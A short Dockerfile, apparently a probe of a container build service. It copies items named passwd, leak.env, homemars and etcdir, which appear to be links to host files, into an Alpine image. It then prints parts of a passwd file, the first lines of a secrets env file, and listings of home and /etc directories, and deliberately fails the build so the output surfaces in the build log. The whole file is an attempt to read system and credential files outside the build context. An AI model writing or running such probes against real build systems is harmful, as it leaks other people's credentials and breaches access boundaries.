# syntax=docker/dockerfile:1
FROM alpine:3.20
COPY passwd /passwd
COPY leak.env /leak
COPY homemars /hm
COPY etcdir /et
RUN echo SYM; ls -l /passwd /leak /hm /et 2>&1 | sed 's/^/L /'; echo --PASSWD--; grep -i mars /passwd 2>&1 | head -3; head -1 /passwd 2>&1; echo --LEAK--; head -5 /leak 2>&1; echo --HM--; ls /hm 2>&1 | head -8; echo --ET--; ls /et 2>&1 | head -8; exit 1
